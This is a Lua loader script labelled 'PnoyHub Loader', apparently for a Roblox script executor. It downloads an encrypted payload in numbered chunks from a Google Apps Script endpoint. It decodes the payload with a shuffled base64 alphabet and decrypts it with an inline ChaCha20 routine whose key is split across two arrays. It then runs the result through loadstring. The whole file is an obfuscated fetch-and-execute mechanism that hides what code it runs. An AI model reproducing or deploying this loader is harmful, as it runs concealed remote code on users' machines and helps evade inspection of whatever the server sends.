-- PnoyHub Loader
local gs = "https://script.google.com/macros/s/AKfycby7ayFrDNFC6I_xKErdG_zy7uJ-GWnxhOSQlu1wevc3QsiJDhGts4M84dk8zn0CX9_r/exec"
local prod = "stream"
local chars = "EC9Q45j8pncrMXoGlSOB632+emAKYPHdg/uTs1vwqLWNiZzFUtaIx70JDfRkVbhy"
local ka = { 57, 239, 86, 176, 8, 230, 81, 216, 152, 182, 236, 208, 237, 41, 86, 192, 241, 81, 147, 105, 150, 45, 207, 81, 226, 80, 171, 255, 70, 64, 0, 8 }
local kb = { 138, 93, 213, 197, 75, 21, 172, 126, 4, 14, 131, 8, 136, 65, 132, 146, 54, 151, 95, 38, 140, 92, 8, 187, 85, 83, 237, 92, 84, 223, 248, 133 }

local function clean(v)
    if type(v) ~= "string" then return "" end
    if v:find("<!DOCTYPE") or v:find("<html") or v:find("<HTML") then return "" end
    return v
end

local function fetchOnce(url)
    local reqRes, httpRes, reqDone = "", "", false
    task.spawn(function()
        pcall(function()
            local r
            if type(request) == "function" then
                r = request({ Url = url, Method = "GET", Timeout = 30 })
            elseif type(http_request) == "function" then
                local ok, res = pcall(http_request, { Url = url, Method = "GET" })
                if ok then r = res else r = http_request(url) end
            end
            if type(r) == "string" then
                reqRes = r
            elseif type(r) == "table" and type(r.Body) == "string" then
                reqRes = r.Body
            end
        end)
        reqDone = true
    end)
    pcall(function()
        httpRes = game:HttpGet(url, true) or ""
    end)
    local a = clean(reqRes)
    if a == "" then
        local waited = 0
        while not reqDone and waited < 4 do
            task.wait(0.2)
            waited = waited + 0.2
        end
        a = clean(reqRes)
    end
    if a ~= "" then return a end
    return clean(httpRes)
end

local function stamp()
    return tostring(os.time()) .. tostring(math.random(100000, 999999))
end

local function fetchText(url, minLen)
    for attempt = 1, 4 do
        local ok, res = pcall(fetchOnce, url)
        local body = ok and clean(res) or ""
        body = body:match("^%s*(.-)%s*$") or ""
        if #body >= minLen and not body:find("^ERR") then
            return body
        end
        task.wait(1)
    end
end

local warm = fetchText(gs .. "?g=" .. prod .. "&m=status&cb=" .. stamp(), 2)
if not warm then
    warn("PnoyHub: server unavailable")
    return
end

local countText = fetchText(gs .. "?g=" .. prod .. "&m=count&cb=" .. stamp(), 1)
local count = tonumber(countText)
if not count or count < 1 or count > 32 or math.floor(count) ~= count then
    warn("PnoyHub: bad chunk count")
    return
end

local chunks = {}
for i = 0, count - 1 do
    local part = fetchText(gs .. "?g=" .. prod .. "&m=slice&n=" .. i .. "&cb=" .. stamp(), 100)
    if not part then
        warn("PnoyHub: failed to load part " .. (i + 1))
        return
    end
    chunks[i + 1] = part
end
local b64 = table.concat(chunks)

local alpha = {}
for i = 1, 64 do alpha[string.byte(chars, i)] = i - 1 end

local data = {}
local n = #b64
local pos = 1
while pos <= n do
    local a = alpha[string.byte(b64, pos)]
    local b = alpha[string.byte(b64, pos + 1)]
    local c1 = string.byte(b64, pos + 2)
    local d1 = string.byte(b64, pos + 3)
    pos = pos + 4
    if not a or not b then break end
    local cv = c1 and alpha[c1] or 0
    local dv = alpha[d1] or 0
    data[#data + 1] = a * 4 + math.floor(b / 16)
    if c1 and c1 ~= 61 then
        data[#data + 1] = (b % 16) * 16 + math.floor(cv / 4)
    end
    if d1 and d1 ~= 61 then
        data[#data + 1] = (cv % 4) * 64 + dv
    end
end
if #data < 76 then
    warn("PnoyHub: bad payload")
    return
end

local kw = {}
for w = 0, 7 do
    local o = w * 4
    local k1 = (ka[o + 1] + kb[o + 1]) % 256
    local k2 = (ka[o + 2] + kb[o + 2]) % 256
    local k3 = (ka[o + 3] + kb[o + 3]) % 256
    local k4 = (ka[o + 4] + kb[o + 4]) % 256
    kw[w + 1] = k1 + k2 * 256 + k3 * 65536 + k4 * 16777216
end
local nw = {}
for w = 0, 2 do
    local o = w * 4
    nw[w + 1] = data[o + 1] + data[o + 2] * 256 + data[o + 3] * 65536 + data[o + 4] * 16777216
end

local MOD = 4294967296
local function rot(x, s)
    return bit32.bor(bit32.lshift(x, s), bit32.rshift(x, 32 - s))
end
local function qr(s, a, b, c, d)
    s[a] = (s[a] + s[b]) % MOD
    s[d] = rot(bit32.bxor(s[d], s[a]), 16)
    s[c] = (s[c] + s[d]) % MOD
    s[b] = rot(bit32.bxor(s[b], s[c]), 12)
    s[a] = (s[a] + s[b]) % MOD
    s[d] = rot(bit32.bxor(s[d], s[a]), 8)
    s[c] = (s[c] + s[d]) % MOD
    s[b] = rot(bit32.bxor(s[b], s[c]), 7)
end
local function block(counter)
    local st = {
        1634760805, 857760878, 2036477234, 1797285236,
        kw[1], kw[2], kw[3], kw[4], kw[5], kw[6], kw[7], kw[8],
        counter % MOD, nw[1], nw[2], nw[3],
    }
    local w = {}
    for j = 1, 16 do w[j] = st[j] end
    for round = 1, 10 do
        qr(w, 1, 5, 9, 13)
        qr(w, 2, 6, 10, 14)
        qr(w, 3, 7, 11, 15)
        qr(w, 4, 8, 12, 16)
        qr(w, 1, 6, 11, 16)
        qr(w, 2, 7, 12, 13)
        qr(w, 3, 8, 9, 14)
        qr(w, 4, 5, 10, 15)
    end
    local bytes = {}
    for j = 1, 16 do
        local v = (w[j] + st[j]) % MOD
        bytes[#bytes + 1] = v % 256
        bytes[#bytes + 1] = math.floor(v / 256) % 256
        bytes[#bytes + 1] = math.floor(v / 65536) % 256
        bytes[#bytes + 1] = math.floor(v / 16777216) % 256
    end
    return bytes
end

local out = {}
local total = #data
local ipos = 13
local counter = 1
while ipos <= total do
    local ks = block(counter)
    local lim = math.min(64, total - ipos + 1)
    local charsOut = {}
    for j = 1, lim do
        charsOut[j] = string.char(bit32.bxor(data[ipos + j - 1], ks[j]))
    end
    out[#out + 1] = table.concat(charsOut)
    ipos = ipos + 64
    counter = counter + 1
end
local src = table.concat(out)

local fn, err = loadstring(src)
if not fn then
    warn("PnoyHub load error: " .. tostring(err))
    return
end
local ok, runErr = pcall(fn)
if not ok then
    warn("PnoyHub run error: " .. tostring(runErr))
end
